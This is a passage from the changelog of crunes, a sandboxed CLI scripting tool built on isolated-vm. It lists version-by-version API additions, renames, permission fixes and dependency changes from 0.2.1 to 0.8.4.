- **Ambiguity errors**: rune and template ambiguity errors show full marketplace@name:rune forms instead of bare names that rendered identically
- **Unresolvable plugin-rune override keys**: config load hard-errors on a bare-form override key that can never resolve, instead of failing silently forever
- **Dead docs flags**: crunes docs intro no longer advertises --global and --format, which had been silently doing nothing

---

## [0.8.4] - 2026-06-24

### Fixed
- **comment-json runtime dep**: mark comment-json as external in esbuild and move to dependencies — it uses internal CJS require() paths that cannot be statically bundled

---

## [0.8.3] - 2026-06-24

### Fixed
- **esbuild runtime dep**: move esbuild back to dependencies — it is dynamically imported at runtime by the npm package resolver and must be available in global installs

---

## [0.8.2] - 2026-06-24

### Changed
- **Dependencies**: move chokidar, comment-json, csv-parse, csv-stringify, json5 from dependencies to devDependencies — all are bundled by esbuild and were incorrectly listed as runtime deps

---

## [0.8.1] - 2026-06-24

### Breaking Changes
- **`help` namespace removed**: `import { help } from '@utils'` now throws. Migrate to `rune.helpSection()` and `rune.helpText()`.
- **`utils.crypto` renamed to `utils.crypt`**: `import { crypto } from '@utils'` now throws. Rename to `crypt`.
- **`.crunes/cache` → `.crunes/caches`**: Local cache directory renamed; delete old `.crunes/cache/` if present.

### Added
- **`notify` namespace**: OS desktop notifications — Windows Toast (WinRT), macOS (`osascript`), Linux (`notify-send`). Permission token: `notify.send`.
- **`globalThis.crypto` (Web Crypto API)**: Full `SubtleCrypto` surface (`digest`, `sign`, `verify`, `encrypt`, `decrypt`, `generateKey`, `importKey`, `exportKey`, `deriveKey`, `deriveBits`, `wrapKey`, `unwrapKey`) injected into the isolate. `CryptoKey` objects are opaque handle-mapped host-side and never cross the ivm boundary.
- **`csv` namespace**: Read/write/stream CSV and TSV; `headers`, `count`, `append`, `appendObjects`; `from`/`to` line slicing on `read`/`readObjects`.
- **`fs.read` line slicing**: `from`/`to` options (1-indexed, negative = from end) on `fs.read` and `fs.prepend`.
- **`fs.prepend`**: Prepend content to a file; creates the file if missing.
- **`fs.watch`**: Chokidar-backed file watcher; fires `create`/`modify`/`delete` events; returns `{ stop() }`.
- **`json` improvements**: Multi-format support, JSONC comment round-trips, `writePath`.
- **`yaml` / `xml` improvements**: `parse`, `stringify`, `readPath`, `readPathAll`, `writePath`; `xml.modify` type corrected; `readPath`/`readPathAll` `defaultValue` → `fallback`.
- **`json.parse` / `json.stringify`**: Exposed on the `json` namespace.
- **`rune` self-inspection**: `rune.key`, `rune.argsSchema`, `rune.commandsSchema`, `rune.helpText`.
- **`rune.helpSection()` / `rune.helpText()`**: Moved from deprecated `help` namespace onto `rune`.
- **npm package imports**: `exports` field resolution + esbuild CJS bundling for npm packages inside the isolate.
- **Schema caching**: `args`/`argsRepl`/`commandsRepl` schemas cached to skip isolate spin-up on repeated invocations.

### Changed
- **`utils.crypto` → `utils.crypt`**: Renamed to free `crypto` name for `globalThis.crypto`.
- **`config.dependencies` dropped**: The allow-list is the sole gate for local npm imports; `dependencies` key removed from config.

### Fixed
- **`$command` / `$commands` always assigned**: Args builder now always sets these fields even when no subcommand is matched.
- **WinRT toast AppID registration**: Lazy HKCU AppID registration for persistent Windows notifications.

---

## [0.8.0] - 2026-06-16

### Breaking Changes
- **`repl` command**: `crunes run-repl` renamed to `crunes repl`; runner export `runRepl` renamed to `repl`; all internal types, resolver, and CLI wiring updated
- **Store scopes removed**: Global (`-g`) and project-scoped (`--project-id`) flags dropped from all store commands; storage keys no longer include a project or global prefix
- **Sandbox import boundary enforced**: Relative imports that escape the rune's plugin or project directory are now blocked at resolve time
- **`check` command removed**: `crunes check` dropped; use `crunes help` instead
- **Permission matchers accept arrays**: `matchers` in permission declarations now take arrays of patterns; `.some()` wrappers removed from all call sites

### Added
- **`repl` lifecycle**: Production-ready REPL with `bannerRepl`, `commandsRepl`, `inputRepl`, `completeInputRepl`; readline history, Ctrl+C, tab completion, slash commands
- **`dispose()` / `disposeRepl()`**: Guaranteed teardown lifecycle exports; called automatically after `run()` and REPL session end
- **`RuneSession` repl mode**: Cross-platform job spawn with fd-based stdio; `RuneSession` handles repl context and cleanup
- **`shell.job.start` non-blocking**: Background jobs no longer block parent process exit; detached wrapper for REPL stdin
- **`rune.job.write` / `shell.job.write`**: Write-capability tokens gate `writeEof` and stdin writes on background jobs
- **`fs.glob` `cwd` option**: `{ cwd: '/abs/path' }` option and `cwd::pattern` permission syntax for explicit base directory scoping
- **Batch permission enforcement**: `run -b` gating via `checkBatchPermission`; batch blocks in `m`, `kb`, `release` rune configs
- **`logger` global**: `console.warn` event; unified `{ type: 'log', level }` console event shape inside isolates
- **`isWildcardMatch`**: New match utility; `isMatch` renamed to `isGlobMatch` across all call sites
- **Build-time permission pattern expansion**: `fs`, `cache`, `sqlite` patterns expand to all sibling forms at build time; `isWildcardMatch` for `shell`/`rune`/`db`/`env`/`store`
- **Bracket token syntax**: `parseBracketKey` and `bracket parseSegment` across `run`, `repl`, `bench`; `--` separator dropped; `--help` interception removed; `help` global injected
- **`docs repl` commands**: `docs run-repl`, `docs args-repl`, `docs banner-repl`, `docs commands-repl`, `docs input-repl`, `docs complete-input-repl` added; sqlite bridge fixed
- **`--ccd` propagated to all subcommands**: `plugin install/enable/disable/uninstall/update` and `template list/apply` now read and write config from `configRoot` when `--ccd` is set
- **Batch plugin auth**: Plugin runes receive a single batch permission pre-flight check via ACI hook-wrapper

### Changed
- **Console events unified**: Isolate-side `console` emits `{ type: 'log', level }` shape for all log levels
- **Wildcard semantics documented**: All permission `Requires` lines document wildcard behaviour; `isMatch` → `isGlobMatch` rename propagated
- **Stale CLI refs purged**: Outdated token/flag references removed from CLI help text, docs, and knowledge-base entries

### Fixed
- **REPL piped input race**: Async queue prevents race condition when consuming piped stdin in REPL mode
- **`shell.job.start` blocking**: Parent process no longer hangs waiting for background job exit
- **Permissions `**/<subpath>` bare rel sibling**: Restored bare relative sibling resolution for double-wildcard glob patterns
- **Runtime stdin buffer corruption**: Fixed stdin data loss when switching between raw and cooked modes
- **REPL JSONL metadata loss**: Section metadata no longer dropped when serializing JSONL output
- **Raw mode leak**: TTY raw mode always restored on REPL exit, even on abrupt termination

---

## [0.7.2] - 2026-06-10

### Added
- **Nested Command Positionals**: Subcommand help output now prints positional argument descriptions
- **Auto Test on Release**: Runs test suite automatically before release bump is applied

### Fixed
- **TypeDoc Section Mapping**: Corrected TypeDoc configuration for sections

---

## [0.7.1] - 2026-06-07

### Added
- feat: support variadic positional arguments and args.\ fallback

### Changed
- docs: expand args/run subcommand documentation and correct args._ descriptions

---

## [0.7.0] - 2026-06-05

### Breaking Changes
- `crunes use` renamed to `crunes run`
- `crunes template use` renamed to `crunes template apply`
- `crunes docs use` renamed to `crunes docs run`
- Rune export function renamed from `use(args)` to `run(args)`
- `permissions.use` lifecycle key renamed to `permissions.run` in all configs and plugin.json files
- `rune.use(key, args?)` utils API renamed to `rune.run(key, args?)`
- `shell.spawn` and `rune.spawn` sessions now require an explicit `.open()` call before sending data; previously the session opened implicitly on first write
- `http.fetch` timeout option removed; use `AbortSignal.timeout(ms)` instead

### Added
- **`http.server` and `ws.server`**: Loopback HTTP and WebSocket servers with path-param routing, piggyback support, sandbox bridge, and permissions
- **WebSocket path routing**: Named path params, specificity-based dispatch, and `pathParams` access on connections
- **`WsServerConnection` request metadata**: `url`, `pathname`, `searchParams`, and `headers` now available on incoming connections
- **`rune.exec` subprocess**: Call another rune as a subprocess and get its `RuneResult` directly
- **`rune.job.*` and `shell.job.*`**: Launch runes and shell commands as background jobs; access stdout/stderr/sections by job ID
- **`shell.spawn` deferred open**: Sessions buffer pending writes until `.open()` is called, allowing handler registration before the process starts
- **`AbortSignal.timeout`**: Available inside isolates for cancellable fetch and shell operations
- **Boolean capability tokens**: Permission declarations now support null-value boolean flags as capability tokens

### Changed
- **Docs system rewrite**: Unified TypeScript walker and formatter for `crunes docs utils` and `crunes docs rune`; overload rendering now produces accurate multi-signature output
- **Permissions double-colon format**: Fixed multi-positional permission scope separator to use `::` for `http.fetch`, `env.read`, `cache`, and `sqlite` (e.g. `cache.read:@project-cache::session-name`)
- **CLI startup performance**: Removed double-spawn re-exec; enabled esbuild code splitting for faster cold starts

### Fixed
- **`fs.glob` virtual-path prefixes**: Glob patterns using virtual roots (`@plugin/`, `@project/`) now resolve correctly
- **Type definitions**: Corrected globals, stream types, and permission doc annotations; removed incorrectly exposed V8 builtins from sandbox type declarations
- **`shell.spawn` isolate-side `open()`**: `open()` is now correctly exposed on the isolate-side session handle

---

## [0.6.0] - 2026-06-02

### Added
- **Web Fetch API Support**: `Headers`, `FormData`, `URLSearchParams`, `Request`, `Blob`, and `global fetch` are now available inside isolates with streaming request and response body support.
- **Sandboxed Shell Streams**: Both `shell.exec` and `shell.execInSession` now support streaming. `exec` accepts a `ReadableStream` on `stdin` and can return stdout as raw `Uint8Array` via `opts.binary`. `execInSession` exposes `stdin` as a `HybridWritableStream` and `stdout`/`stderr` as `HybridReadableStream` handles for real-time interactive processes.
- **WHATWG Streaming APIs**: `ReadableStream`, `WritableStream`, and `TransformStream` are now available inside isolates for `crypto`, `codec`, and `archive` operations.
- **`fs` Web Streams Support**: `fs.readStream` and `fs.writeStream` expose WHATWG-compliant stream handles for piping file I/O inside isolates.
- **`docs` Project-Relative File Paths**: `crunes docs` text output now includes project-relative file paths alongside module entries.
- **`intro` AI Context Expansion**: `crunes docs intro` now includes missing import and config context to better orient AI models in new projects.

### Changed
- **`args.$command` / `args.$commands` (Breaking)**: Renamed `args.command` and `args.commands` to `args.$command` and `args.$commands`. Command tokens are now stripped from `args._` so positional arrays no longer include the sub-command string.
- **`shell.exec` Strict Return Shape (Breaking)**: `shell.exec` now returns a strict plain `ShellResult` object (`{ stdout, stderr, exitCode, ok }`) instead of a mixed object with extra properties.
- **Permissions Multi-Positional Standard**: Permission scopes with multiple positional segments now use the `capability:pos1::pos2` format — `::` separates each additional positional beyond the first (e.g. `cache.read:@project-cache::session-name`). Single-positional scopes like `fs.read:@project/**` are unchanged.
- **Dependencies**: Bumped all dependencies to Node 22/24 compatibility. `better-sqlite3` is now an optional dependency.

### Fixed
- **Absolute FS Permission Paths**: Absolute filesystem paths in permission declarations are now relativized before pattern matching, resolving false-denial bugs when using absolute paths in `fs.read` / `fs.write` scopes.
- **Ecosystem Defects (11 fixes)**: Resolved 11 cross-cutting defects across CLI commands with expanded test coverage.
- **`doctor` PATH Warning**: Downgraded the missing global `PATH` check from an error to a warning to support local development environments without a globally installed CLI.
- **HTTP Streaming**: Fixed `body()` returning empty on streaming-upload responses; fixed `Content-Type` boundary stripping when reconstructing `FormData` from multipart wire format.
- **Stream Pipeline Stability**: Fixed async stream pipeline teardown, `--yes` flag propagation across nested commands, and type definition mismatches in `db` and `shell` result shapes.

---

## [0.5.10] - 2026-05-31

### Added
- **Local Project Storage**: New `@local-project-cache` and `@local-project-sqlite` virtual prefixes store data in `.crunes/caches/` and `.crunes/sqlite/` within the project directory, alongside matching `@global-project-*`, `@global-plugin-*`, and `@local-project-plugin-*` prefixes replacing the old `@project-*` / `@plugin-*` naming.
- **Local Config Overrides**: `config.local.json` and `project.local.json` are merged on top of their base counterparts at load time, allowing machine-specific overrides without modifying committed config.
- **Separate Args Lifecycle Permissions**: `args` lifecycle now enforces its own permission scope independently from `use` to prevent privilege leakage across lifecycle phases.
- **utils.db Network Database Client**: New `utils.db` namespace provides a unified HTTP-based database client for interacting with remote SQL databases over a REST API.
- **codec Namespace**: Encoding utilities (base64, hex, etc.) extracted from `utils.crypto` into a dedicated `utils.codec` namespace for clearer separation of concerns.
- **sqlite.run() Multi-Statement Support**: New `run(sql)` method on `SqliteHandle` executes raw multi-statement SQL strings (schema init, migrations) without parameter binding.
- **cache.has() Method**: New `has(key)` method on `CacheHandle` returns whether a key exists and has not expired without retrieving the value.
- **fs.append, fs.appendAsBytes, fs.chmod**: Three new filesystem utilities — `append` and `appendAsBytes` write to files without truncating, `chmod` sets file permissions.

---

## [0.5.9] - 2026-05-26

### Added
- **Recursively Nested Commands**: Sandboxed arguments parser (`ArgBuilder`) now supports recursive `.command()` groups and sub-actions (e.g., `remote add`).
- **Positional Parameter Mapping**: Automatically maps parsed positional arguments (e.g. `<name>`, `[url]`) directly to named keys (e.g. `args.name`, `args.url`) inside the `use(args)` lifecycle.
- **Implicit Command Helpers**: Automatically exposes space-separated `args.command` and array `args.commands` for quick sub-routing.
- **V8 Isolate Safe Arg-Building**: Compiles argument schemas completely inside the bootstrap isolate sandbox before cloning to prevent `isolated-vm` function cloning errors.
- **Progressive Help Subcommands**: Added dedicated `crunes docs use` and `crunes docs args` subcommands to progressively guide users through CLI actions instead of reading the entire handbook.
- **Indented Tree Help Formatting**: Renders nested commands, options, and positionals using a structured tree layout with relative indentation offsets.

### Changed
- **Ecosystem ACI Skill Integration**: Updated `crunes-write-rune` prompt templates to document recursive nested commands and automatic positional schema mappings.

---

## [0.5.8] - 2026-05-26

### Fixed
- **Sandbox setTimeout routing corrected**: Fixed `globalThis.setTimeout` inside isolate sandboxes to correctly route to the unref'd host timer bridge (`$__utils_time_after`) instead of the ref'd one, preventing background timeout guards (like in `chat.js`) from holding the process alive after all other active operations have finished.

---

## [0.5.7] - 2026-05-26

### Fixed
- **Rune process hang after completion**: Host-side `setTimeout` handles backing `time.after` are now `.unref()`'d, so a pending timeout (e.g. a race-pattern guard timer) no longer keeps the CLI process alive after the rune has already returned its result.

---

## [0.5.6] - 2026-05-26

### Added
- **Global Sandbox APIs**: Standard timing functions (`setTimeout`, `clearTimeout`, `setInterval`, `clearInterval`) and encoding utility classes (`TextEncoder`, `TextDecoder`) are now exposed globally on `globalThis` inside execution isolates.
- **Isolated Types**: Added a dedicated `src/rune/api/types-globals/` directory and `typedoc-globals.json` compilation configuration to isolate global types from standard libraries.
- **Ignored Dynamic Files**: Added `INTRO.md` and `globals-api.json` to respective `.gitignore` files to keep on-demand files untracked.

### Changed
- **Renamed Types Directory**: Moved core type definitions folder from `types` to `types-utils` to establish structural naming consistency alongside `types-lifecycle`.

### Fixed
- **Virtual Root Named Permissions**: Resolved a bug in the permission matching store where named sub-scopes (e.g., `cache.read:@project-cache:chat-session`) containing colons were incorrectly matched, ensuring cache and SQLite exact scoping is fully recognized.

---

## [0.5.5] - 2026-05-26

### Added
- **`crypto` encoding conversions**: Added `toHex`, `fromHex`, `toBase64`, `fromBase64`, `fromUtf8`, `toUtf8` as pure in-isolate synchronous helpers on the `crypto` namespace for ergonomic byte ↔ string conversions without host round-trips.
- **`crypto.hmac` family**: Added `hmac`, `hmacAsHex`, and `hmacAsBase64` for HMAC-based message authentication.
- **`crypto.encrypt` / `crypto.decrypt`**: Added symmetric encryption and decryption (e.g. `aes-256-cbc`, `aes-256-gcm`) returning raw `Uint8Array`.
- **`fs.remove`**: Deletes a file or directory; accepts an optional `{ recursive }` flag. Requires `fs.write:` permission.
- **`fs.move`**: Moves a file or directory between paths with automatic cross-volume copy-delete fallback. Requires `fs.read:` and `fs.write:` permissions.
- **`fs.stat`**: Returns file metadata (`size`, `mtime`, `birthtime`, `isFile`, `isDirectory`). Requires `fs.read:` permission.
- **`fs.mkdir`**: Recursively creates empty directory structures. Requires `fs.write:` permission.
- **`fs.readAsBytes`**: Reads a file as raw binary `Uint8Array`. Requires `fs.read:` permission.
- **`fs.writeAsBytes`**: Writes raw binary `Uint8Array` to a file, creating parent directories as needed. Requires `fs.write:` permission.
- **`archive.tar` / `archive.untar` `opts.gzip` option**: Both methods now accept an optional third argument `{ gzip?: boolean }`. `tar` defaults to `gzip: true` (compressed). `untar` auto-detects compression from the file's magic bytes when `gzip` is omitted, so callers rarely need to specify it.
- **`http.fetch` multipart body**: `body` now accepts a `MultipartEntry[]` array (with `name`, `value`, optional `filename` and `contentType`) to send `multipart/form-data` requests, including binary `Uint8Array` file parts.
- **`md.blockquote`**: Renders a Markdown blockquote block.
- **`TextEncoder` / `TextDecoder` polyfills**: Both classes are now available globally inside rune isolates.
- **`archive` example `tar-demo` rune**: Demonstrates `tar`, `untar`, `targz`, and `untargz` in a single runnable example.

### Changed
- **`crypto` API is now fully async across binary-boundary methods**: `hash`, `hashAsHex`, `hashAsBase64`, `hmac`, `hmacAsHex`, `hmacAsBase64`, `encrypt`, and `decrypt` now return `Promise`. This eliminates `Array.from()` overhead on large binary inputs by using `ArrayBuffer` transfer via the async `isolated-vm` bridge. `uuid`, `randomHex`, `randomBase64`, and all encoding converters remain synchronous.
- **Updated `crypto.d.ts`**: All async methods now declare `Promise<Uint8Array>` or `Promise<string>` return types.
- **`archive.tar` / `archive.untar`**: Replaced the separate `targz` / `untargz` methods with a unified `opts.gzip` option on `tar` and `untar`. Pass `{ gzip: true }` for compressed archives. `targz` and `untargz` are removed.
- **`json.get` renamed to `json.readPath`** and **`json.getAll` renamed to `json.readPathAll`** for API clarity. **Breaking** — runes calling `json.get` / `json.getAll` must be updated.

### Fixed
- **`isolated-vm` binary data marshalling**: Resolved a bug where `Uint8Array` values passed from the isolate to host bridges via `applySync` arrived empty. The fix uses `ArrayBuffer` transfer via async `apply` for all binary-input host calls, and explicit `Array.from()` + `result: { copy: true }` was replaced with proper async bridging.
- **`$__crypto_hash_hex` / `$__crypto_hash_base64` host bridges**: Wrapped bare function references in explicit handlers that normalise `ArrayBuffer` input (matching the pattern of all other binary bridges).
- **`release` rune**: Fixed `json.get` calls (renamed to `json.readPath` in this release) so the release rune is operational again.
- **Example `.gitignore` files**: Added `.gitignore` to all 11 examples that were missing one, including common IDE exclusions (`.vscode/`, `.idea/`, `*.iml`). The `archive` example additionally ignores its runtime-generated `backups/` and `restore/` directories. The `unified-paths` example `.gitignore` was updated with the same IDE exclusions.

---

## [0.5.4] - 2026-05-25

### Fixed
- **Sub-namespace dynamic documentation**: Fixed walkUtilsDocs to recursively walk and format nested TypeScript namespaces (e.g. `crypto.hash`), ensuring `hash.hex` and `hash.base64` are accurately included in the handbook.
- **Dynamic list index prefixing**: Corrected a mapping bug that accidentally passed loop candidate indices to the walker, removing unexpected prefix numbers (e.g. `1.open(...)` -> `open(...)`).

---

## [0.5.3] - 2026-05-25

### Added
- **Dynamic Gated API Permissions inside JSDoc**: Documented sandboxed execution permissions directly inside TypeScript `.d.ts` declaration comments for all namespaces (`archive`, `cache`, `env`, `fs`, `http`, `rune`, `shell`, `sqlite`, `ws`), enabling automatic dynamic compiler extraction.
- **Concise Namespace Headers**: Streamlined namespace headers inside the dynamically generated handbook (e.g. `### fs` and `### ws`) to avoid confusing `utils.` prefixing.

### Fixed
- **ESM Code Recipe Optimizations**: Corrected handcrafted code recipes in `crunes docs intro` to be 100% accurate, idiomatic, return `RuneSection[]` structures, cleanly close connections (`db.close()`), and sleep/delay to receive websocket frames (`await time.after(500)`).
- **Glob slash escaping**: Escaped inner slashes in JSDoc comments to prevent premature syntax termination in TypeScript files.

---

## [0.5.2] - 2026-05-25

### Fixed
- **Code Recipe Accuracy in `crunes docs intro`**:
  - Corrected all namespace recipes to use idiomatic `@utils` ESM imports (`import { ws } from '@utils'`, etc.) instead of deprecated `utils` access.
  - Aligned the `ws` recipe with accurate `.on('message')` callbacks registered before socket `.open()`.
  - Corrected the `sqlite` recipe to invoke `.open('@project-sqlite')` and use the proper `.exec(...)` write interface.
  - Fixed `cache.set` recipe parameter order to use `ttl` seconds directly instead of a nested config object.
  - Corrected the `shell` recipe to use the accurate `shell.exec` method.
  - Refined the welcome statement and title to position Crunes as a fast sandboxed scripting environment.

---

## [0.5.1] - 2026-05-25

### Added
- **Dynamic Crunes Intro Command (`crunes docs intro`)**:
  - Compiles a complete, self-contained Markdown or JSON primer of the entire Crunes ecosystem.
  - Dynamically walk and format TypeDoc signatures for the `@utils` API reference using actual `.d.ts` types.
  - Fully unwrap and document custom return object properties and methods (e.g. `FetchResponse`, `CacheHandle`, `SqliteHandle`) even when wrapped in a `Promise<...>`.
  - Introspect local workspace configurations, dynamic isolate-resolving and inlining argument schemas, descriptions, and rules for all active project runes (`release`, `m`, `kb`).
  - Added `-g, --global` flag to bypass project introspection and generate a clean, pure-ecosystem manual.
  - Added `--out <path>` flag to write the compiled handbook to a file, and `--format md|json` support.

---

## [0.5.0] - 2026-05-25

### Added
- **WebSocket Support**:
  - Added `utils.ws` WebSocket client namespace to the sandboxed utils API.
  - Added sandboxed raw binary frame transmission (`Uint8Array` / `ArrayBuffer`) via `.sendBinary(data)`.
  - Added dedicated `'binary'` event in sandboxed event listeners yielding a raw `Uint8Array`.
  - Added `.closed()` method and full `WebSocketError` replication inside the isolate.
  - Zero-copy host-side memory wrapping using `ivm.ExternalCopy` native array transfers across isolate boundaries.
- **Interactive Shell Namespace**:
  - Exposed `utils.shell.exec(cmd)` and `utils.shell.execInSession(cmd)` for live command spawn streams, expect patterns, and terminal processes.
  - Added `--ccd` global flag to specify a separate config directory, allowing project-isolated `.crunes/` roots.
- **Rich Sandboxed Utilities (`@utils` module)**:
  - Exposed the `@utils` virtual ESM module for importing `fs`, `md`, `tree`, `section`, `crypto`, `sqlite`, etc. via `import { ... } from '@utils'`.
  - Added `utils.crypto`: SHA/MD5 hashing, UUID generation, and secure random hex/base64 byte strings.
  - Added `utils.sqlite`: high-performance `better-sqlite3`-backed SQLite client with persistent tables and scoped-by-project handle management.
  - Added `utils.cache`: named TTL key-value store for rune sandboxes.
  - Added `utils.archive`: native `zip`, `unzip`, `tar`, and `untar` operations.
  - Added `utils.yaml`, `utils.xml`, and `utils.json` with fully sandboxed `.read()`, `.write()`, and `.modify()` with comment-preserving round-trips.
  - Added `utils.fs.write` and `utils.fs.replace` tools for in-sandbox file writes.
  - Added `utils.fs.resolve` and `expandDirectories` option to `utils.fs.glob`.
  - Added `section` output filter with micromatch glob pattern support.
- **Declarative Rune Argument Builder**:
  - Added `args()` schema-driven builder API for rune argument parsing.
  - Added `crunes help rune` subcommand group with batch `-a` flag and `--format json`.
- **New Management Subcommands**:
  - Added `crunes job` command with ownership model (rune-spawned processes, kill, list, prefix-match kill) and `crunes jobs` command group.
  - Added `crunes cache` and `crunes sqlite` management command suites to provision, list, and delete sandboxed resources scoped by project.
  - Introduced TypeDoc-based API walkers: `crunes docs utils` and `crunes docs rune` (renamed from `crunes help`).
  - Added `m` (Module Structural Context) and `kb` (Knowledge Base Context) bundled context runes for AI model integration.
- **Plugin & Module Enhancements**:
  - Added support for `@plugin/` and `@project/` virtual module prefixes for plugin and project runes respectively.
  - Auto-permitted `.crunes/` reads for project runes.
  - Isolated local plugin dependencies in their own install directory without polluting the workspace.
- **Unified Path Resolution**:
  - Introduced virtual roots, dotfile-based permission grants, and consistent token format across all `utils.fs` operations.
  - Plugin runes auto-receive `fs.read:@plugin/**` in their effective permission set.

### Changed
- **Restructured codebase**: Reorganized `src/` into clean, feature-first modular directories: `cli`, `rune`, `job`, `marketplace`, `plugin`, `project`, `shared`, `store`, `cache`, `sqlite`, `docs`, `template`.
- **Breaking**: Renamed WebSocket `.send()` to `.sendText(msg)` for clean method symmetry with `.sendBinary()`.
- **Breaking**: Renamed shell methods to `.exec()` and `.execInSession()` inside `utils.shell` (previously `shell.run` capability string, now `shell.exec`).
- **Breaking**: Standardized `use`, `check`, and `bench` command arguments to consistent CLI syntax with explicit positional/flag tiers.
- Renamed `help` command group to `docs` and `jobs` command group to `job`; cache and sqlite resources are now scoped by project.
- Moved `getProjectKey` and `shortHash` to `src/project/` as the unified project identity module.
- Placed batching `+` token behind an explicit `-b` flag (`crunes -b use key1 + key2`); bare `+` tokens are no longer treated as batch separators without the flag.
- CLI now rejects rune keys starting with hyphens to catch misplaced global flags early.
- Decoupled identity metadata (author, description, homepage) from `plugin.json` and delegated to `marketplace.json`.
- Moved inline syntax documentation to `addHelpText` to reduce noise in top-level help output.
- Enforced `.crunes-plugin/` folder naming for remote marketplace plugin resolution.
- Strict namespaced permissions: migrated all permission declarations to `permissions.use.allow` format in `plugin.json`/`config.json`.
- Restricted `hostRequire` strictly to pre-approved safe Node.js builtins to prevent sandbox escapes.
- Resolved V8 isolate memory bloat by switching to `ivm.ExternalCopy` native array transfers across boundaries.
- Updated CI publish workflow: added a build step before test and publish so TypeDoc-generated `utils-api.json` exists.
- Updated TypeDoc output path from `src/help` to `src/docs` following the rename.

### Fixed
- Fixed `release` verification rune: corrected `program.js` path resolution, replaced bare `shell(...)` calls with `shell.exec(...)`, and aligned permission capability strings.
- Fixed `yaml` round-trip to preserve implicit `null` values and flow sequence style on `.modify()`.
- Fixed plugin uninstall to not delete the source directory when removing a local plugin.
- Fixed `rune create`, `template create`, and `plugin create` scaffolding to use the `use(args)` lifecycle API.
- Fixed plugin `create` scaffolding to emit namespaced permissions schema in `plugin.json`.
- Fixed `isolated-vm` stale `opts` 4th argument removal from isolate execution bridge.
- Fixed marketplace to correctly enforce `.crunes-plugin` folder for remote marketplace resolution.
- Fixed plugin update to preserve permissions correctly when bumping a plugin version.
- Fixed `--cwd` placement in `rune spawn` to correctly propagate the working directory.
- Fixed security: restricted `hostRequire` to builtins to prevent sandbox escape via dynamic require.

---

## [0.4.6] - 2026-05-02

### Changed
- Renamed npm package from `@darkrymit/crunes` to `@darkrymit/crunes-cli`.
- Renamed Claude Code plugin from `crunes` to `crunes-aci`.

---

## [0.4.5] - 2026-05-02

### Fixed
- Fixed update check URL and install instruction still pointing to `@darkrymit/context-runes`.
- Fixed `User-Agent` header in marketplace and install HTTP calls still using `context-runes-cli`.
- Fixed remaining `[context-runes]` log prefixes in the ACI hook wrapper.
- Fixed all interactive `intro()` prompts still displaying `context-runes` to users.
- Fixed `.crunes/config.json` rune path still referencing the old `.context-runes/` prefix.

### Changed
- Publish workflow: tag pattern narrowed to semver-only, `workflow_dispatch` added for manual triggering, concurrency guard added.

---

## [0.4.4] - 2026-05-02

### Changed
- Migrated package identity from `@darkrymit/context-runes` to `@darkrymit/crunes-cli`.
- Project config folder renamed from `.context-runes/` to `.crunes/`.
- Plugin manifest folder renamed from `.context-runes-plugin/` to `.crunes-plugin/`.
- Global store path changed from `~/.context-runes` to `~/.crunes`.
- Isolate env variable renamed from `CONTEXT_RUNES_PLUGIN_ROOT` to `CRUNES_PLUGIN_ROOT`.
- Version history re-baselined from `1.x.x` to `0.x.x`.

---

## [0.4.3] - 2026-04-21

### Fixed
- Fixed `fs.glob` permission enforcement. Glob patterns are now canonicalized (ensuring a `./` prefix for relative paths) before being checked against the permission list, resolving a regression where `fs.glob` calls were incorrectly denied when using the normalized syntax.

---

## [0.4.2] - 2026-04-20

### Added
- Added automatic path normalization for filesystem permissions (`fs.read`, `fs.exists`, `fs.glob`). Permission declarations can now use either bare paths (e.g., `package.json`) or prefixed paths (e.g., `./package.json`); both are automatically mapped to the internal canonical form.

---

## [0.4.1] - 2026-04-20

### Fixed
- Extracted CLI program factory to `src/program.js` to enable isolated testing of command definitions and completion logic.
- Fixed shell completion handlers to correctly receive the program instance, resolving failures in `bash`, `zsh`, `fish`, and `powershell` tab-completion.
- Formatted completion choices to ensure consistent behavior across different shells.

---

## [0.4.0] - 2026-04-20

### Added
- Added `crunes completions` command group with shell-specific handlers for bash, zsh, fish, and PowerShell.
- Added `crunes completions install <shell>` to automatically append the completion hook to the appropriate shell profile (idempotent).
- Completion candidates dynamically include rune keys from the current project config and plugin names from the global registry.
- Added `@plugin/` path prefix support in `utils.fs` so plugin runes can read files relative to their own plugin directory.
- Added `~/` path prefix support in `utils.fs` to resolve paths relative to the user's home directory.

### Changed
- Refactored `src/cli.js` to lazy-load all command handlers via dynamic `import()` at action time, reducing startup overhead for commands that are not invoked.
- Reworked `utils.fs` permission token generation: paths are now canonicalized to `./`-relative form before being checked against the permission list, making permission declarations consistent regardless of how the path was passed.
- Plugin runes automatically receive `fs.read:@plugin/**` in their effective permission set.

---

## [0.3.12] - 2026-04-20

### Added
- Added `AGENTS.md` and symlinks (`GEMINI.md`, `CLAUDE.md`) to guide AI coding assistants on project architecture and release workflows.
- Improved the `release` context rune to dynamically monitor version synchronization across `package.json`, `package-lock.json`, and `src/cli.js`.

### Fixed
- Fixed CI workflow to correctly use `npm test` (Vitest) instead of Node's built-in test runner.
- Replaced the `prepare` lifecycle hook with `prepack` in `package.json` to avoid redundant builds during `npm install`.
- Synchronized internal CLI version with `package.json`.

---

## [0.3.11] - 2026-04-20

### Changed
- Optimized test suite to focus on API contracts: removed redundant prose assertions that duplicated snapshot coverage, merged overlapping `PermissionError` tests, and dropped trivial factory-function tests with no branching logic.

---

## [0.3.10] - 2026-04-19

### Changed
- Internal version bump for npm sync.

---

## [0.3.9] - 2026-04-17

### Fixed
- Fixed `isolated-vm` segmentation faults on macOS + Node 20+ by dynamically injecting `--no-node-snapshot`.

---

## [0.3.8] - 2026-04-17

### Added
- Added granular trace logging inside `isolated-vm` lifecycle to pinpoint macOS segfaults.

---

## [0.3.7] - 2026-04-17

### Added
- Hardened error catching and added `--verbose` trace logs around execution to debug silent crashes.

---

## [0.3.6] - 2026-04-17

### Added
- Added `--verbose` global flag to print full stack traces on rune failures.

---

## [0.3.5] - 2026-04-17

### Changed
- Version bump to synchronize npm release.

---

## [0.3.4] - 2026-04-17

### Fixed
- Updated documentation to accurately reflect the latest CLI argument syntax, key parsing, and global flags.

---

## [0.3.3] - 2026-04-17

### Fixed
- Fixed a bug causing `crunes create` to output a non-standard config shape.
- Fixed an `isolated-vm` relative module resolution issue that led to crashes in nested imports.

---

## [0.3.2] - 2026-04-17

### Changed
- Wrapped markdown sections in ` ```md ``` ` fenced blocks.

---

## [0.3.1] - 2026-04-17

### Added
- Added support for `marketplace@plugin:key` syntax in template list/use commands.

---

## [0.3.0] - 2026-04-17

### Added
- Introduced the `use` command, `template` group, `bench`, `version`, and auto-resolve functionality.

---

## [0.2.1] - 2026-04-17

### Fixed
- Fixed isolate bootstrap sources embedding via esbuild plugin.

---

